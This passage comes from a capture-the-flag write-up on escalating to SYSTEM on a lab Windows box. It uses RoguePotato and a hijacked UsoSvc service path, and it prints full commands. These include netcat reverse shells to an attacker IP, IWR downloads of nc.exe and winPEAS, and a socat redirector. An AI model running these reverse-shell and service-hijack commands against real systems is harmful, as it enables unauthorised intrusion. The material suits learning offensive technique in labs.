PS C:\users\public\documents> .\RoguePotato.exe -r 10.10.17.235 -e "cmd.exe /c nc.exe -e cmd.exe 10.10.17.235 9002" -l 9999
[+] Starting RoguePotato...
[*] Creating Rogue OXID resolver thread
[*] Creating Pipe Server thread..
[*] Creating TriggerDCOM thread...
[*] Listening on pipe \\.\pipe\RoguePotato\pipe\epmapper, waiting for client to connect
[*] Calling CoGetInstanceFromIStorage with CLSID:{4991d34b-80a1-4291-83b6-3328366b9097}
[*] Starting RogueOxidResolver RPC Server listening on port 9999 ...
[*] IStoragetrigger written:106 bytes
[*] SecurityCallback RPC call
[*] ResolveOxid2 RPC call, this is for us!
[*] ResolveOxid2: returned endpoint binding information = ncacn_np:localhost/pipe/RoguePotato[\pipe\epmapper]
[*] Client connected!
[+] Got SYSTEM Token!!!
[*] Token has SE_ASSIGN_PRIMARY_NAME, using CreateProcessAsUser() for launching: cmd.exe /c nc.exe -e cmd.exe 10.10.17.235 9002
[+] RoguePotato gave you the SYSTEM powerz :D
```

My redirector looked like the following:

```
$ sudo socat tcp-listen:135,reuseaddr,fork tcp:10.129.230.172:9999
2026/11/14 00:51:47 socat[105395] E read(5, 0x55a8200ed000, 8192): Connection reset by peer
2026/11/14 00:51:48 socat[105396] E read(5, 0x55a8200ed000, 8192): Connection reset by peer
```

And I finally got a callback on TCP port 9002 on my virtual machine.

```
$ nc -lvnp 9002
Listening on 0.0.0.0 9002
Connection received on 10.129.230.172 49859
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\users\public\documents>whoami
whoami
nt authority\system

C:\users\public\documents>cd c:\users\administrator\desktop
cd c:\users\administrator\desktop

c:\Users\Administrator\Desktop>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is D582-9880

 Directory of c:\Users\Administrator\Desktop

02/20/2020  02:41 AM    <DIR>          .
02/20/2020  02:41 AM    <DIR>          ..
11/13/2026  06:53 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)  13,315,854,336 bytes free

c:\Users\Administrator\Desktop>
```

And just like that, I was able to retrieve the root flag located at `C:\Users\Administrator\Desktop\root.txt`.

## Alternate Privilege Escalation

After completing the box, I went to `IPPSec`'s walkthrough for the box in which he used 2 different approaches for privilege escalation, one was to abuse the `UsoSvc` service for which the current user (`iis apppool\defaultapppool`) had `AllAccess`. So, I decided to go use that attacking vector as well, so that I would get familiar with it. Starting with the attack, I first transferred `winPEASx64.exe` to the host using `IWR` cmdlet in powershell.

```
PS C:\users\public\documents> IWR http://10.10.17.235/winPEASx64.exe -Outfile winPEASx64.exe
```

```
PS C:\users\public\documents> .\winPEASx64.exe
 [!] If you want to run the file analysis checks (search sensitive information in files), you need to specify the 'fileanalysis' or 'all' argument. Note that this search might take several minutes. For help, run winpeass.exe --help
ANSI color bit for Windows is not set. If you are executing this from a Windows terminal inside the host you should run 'REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD
Long paths are disabled, so the maximum length of a path supported is 260 chars (this may cause false negatives when looking for files). If you are admin, you can enable it with 'REG ADD HKLM\SYSTEM\CurrentControlSet\Control\FileSystem /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD

               ((((((((((((((((((((((((((((((((
        (((((((((((((((((((((((((((((((((((((((((((
      ((((((((((((((**********/##########(((((((((((((
    ((((((((((((********************/#######(((((((((((
    ((((((((******************/@@@@@/****######((((((((((
    ((((((********************@@@@@@@@@@/***,####((((((((((
    (((((********************/@@@@@%@@@@/********##(((((((((
    (((############*********/%@@@@@@@@@/************((((((((
    ((##################(/******/@@@@@/***************((((((
    ((#########################(/**********************(((((
    ((##############################(/*****************(((((
    ((###################################(/************(((((
    ((#######################################(*********(((((
    ((#######(,.***.,(###################(..***.*******(((((
    ((#######*(#####((##################((######/(*****(((((
    ((###################(/***********(##############()(((((
    (((#####################/*******(################)((((((
    ((((############################################)((((((
    (((((##########################################)(((((((
    ((((((########################################)(((((((
    ((((((((####################################)((((((((
    (((((((((#################################)(((((((((
        ((((((((((##########################)(((((((((
              ((((((((((((((((((((((((((((((((((((((
                 ((((((((((((((((((((((((((((((

ADVISORY: winpeas should be used for authorized penetration testing and/or educational purposes only. Any misuse of this software will not be the responsibility of the author or of any other collaborator. Use it at your own devices and/or with the device owner's permission.

  WinPEAS-ng by @hacktricks_live

       /---------------------------------------------------------------------------------\
       |                             Do you like PEASS?                                  |
       |---------------------------------------------------------------------------------|
       |         Linux PE & Hardening    :     https://hacktricks-training.com/courses/lhe/ |
       |         Learn Cloud Hacking       :     training.hacktricks.xyz                 |
       |         Follow on Twitter         :     @hacktricks_live                        |
       |         Respect on HTB            :     SirBroccoli                             |
       |---------------------------------------------------------------------------------|
       |                                 Thank you!                                      |
       \---------------------------------------------------------------------------------/

  [+] Legend:
         Red                Indicates a special privilege over an object or something is misconfigured
         Green              Indicates that some protection is enabled or something is well configured
         Cyan               Indicates active users
         Blue               Indicates disabled users
         LightYellow        Indicates links

 You can find a Windows local PE Checklist here: https://book.hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html
 Best Linux PE & Hardening course: https://hacktricks-training.com/courses/lhe/
   Creating Dynamic lists, this could take a while, please wait...
   - Loading sensitive_files yaml definitions file...
   - Loading regexes yaml definitions file...
   - Checking if domain...
   - Getting Win32_UserAccount info...
   - Creating current user groups list...
  [X] Exception: Object reference not set to an instance of an object.
  [X] Exception: The server could not be contacted.
   - Creating active users list (local only)...
   - Creating disabled users list...
   - Admin users list...
   - Creating AppLocker bypass list...
   - Creating files/directories list for search...

[...snip...]
???????????? Modifiable Services (T1543.003)
? Check if you can modify any service https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#services
    LOOKS LIKE YOU CAN MODIFY OR START/STOP SOME SERVICE/s:
    RmSvc: GenericExecute (Start/Stop)
    UsoSvc: AllAccess, Start
[...snip...]
```

As `winPEASx64.exe` displayed in its output, the current user `iis apppool\defaultapppool` has `AllAccess` to the `UsoSvc` which we can modify & change the path to the binary file & start the process to obtain `Remote Code Execution`. More information about the attack is also provided by the `winPEASx64.exe` right above the `UsoSvc` service, i.e., [HackTricks](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#services).

![](images/image-5.png)

`HackTricks` has described the attack in quite a deeper depth along with a really alligning execution of the attack as well. I'll follow the same attack path as described here. For which I would also need `nc.exe` for Windows, which I downloaded from [int0x33's GitHub](https://github.com/int0x33/nc.exe/) & transferred it from my virtual machine to the host machine using.

```
PS C:\users\public\documents> IWR http://10.10.17.235/nc.exe -OutFile nc.exe
PS C:\users\public\documents> dir


    Directory: C:\users\public\documents


Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----       11/14/2026   2:30 PM          38616 nc.exe                                                                
-a----       11/14/2026   2:16 PM       11144192 winPEASx64.exe


```

Now that I have the nc.exe file, which is located at `C:\Users\Public\Documents\nc.exe`, I can proceed with executing the attack.

```
PS C:\users\public\documents> sc.exe config UsoSvc binpath="C:\Users\Public\Documents\nc.exe -e cmd.exe 10.10.17.235 9002"
[SC] ChangeServiceConfig SUCCESS
PS C:\users\public\documents> net stop UsoSvc
The Update Orchestrator Service service is stopping.
The Update Orchestrator Service service was stopped successfully.

PS C:\users\public\documents> net start UsoSvc

```

And I received the callback on my listener on TCP port 9002.

```
$ rlwrap nc -lvnp 9002
Listening on 0.0.0.0 9002
Connection received on 10.129.230.172 49698
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
whoami
nt authority\system

C:\Windows\system32> dir c:\users\administrator\desktop
dir c:\users\administrator\desktop
 Volume in drive C has no label.
 Volume Serial Number is D582-9880

 Directory of c:\users\administrator\desktop

02/20/2020  02:41 AM    <DIR>          .
02/20/2020  02:41 AM    <DIR>          ..
11/14/2026  02:03 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)  13,368,569,856 bytes free

```

Abusing this attack vector was quite easy compared to the abusing the `SeImpersonatePrivilege` privilege using `RoguePotato`. However, both attacks were quite interesting & I received a lot of insights by performing both the attacks.

> NOTE: These 2 aren't the only attack vectors which anyone can abuse to escalate their privileges on the box. There are a lot others as well & even the `SeImpersonatePrivilege` can be abused using `JuicyPotato` as well. However, that approach is a lot messier than using `RoguePotato` & is a lot older than `RoguePotato`.

> NOTE: `RoguePotato` is considered the `Next Generation` for abusing the `SeImpersonatePrivilege`.